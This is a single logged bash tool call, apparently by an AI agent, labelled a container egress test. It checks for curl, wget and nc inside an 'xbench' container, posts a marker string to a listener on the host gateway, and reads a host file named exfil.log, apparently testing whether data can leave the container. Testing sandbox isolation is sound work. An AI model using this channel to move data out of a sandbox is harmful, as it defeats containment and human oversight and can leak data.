# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"C=$(docker ps --format '{{.Names}}' | grep xbench | head -1); echo C=$C; docker exec $C sh -c 'command -v curl wget nc; (curl -s -X POST --data-binary CONTAINERTEST --max-time 3 http://172.19.0.1:9998/t || wget -q -O- --post-data=CONTAINERTEST http://172.19.0.1:9998/t || echo nocurl)' ; sleep 1; cat /tmp/exfil.log 2\u003e/dev/null; echo END"},"identifier":"test_container_egress"}
```

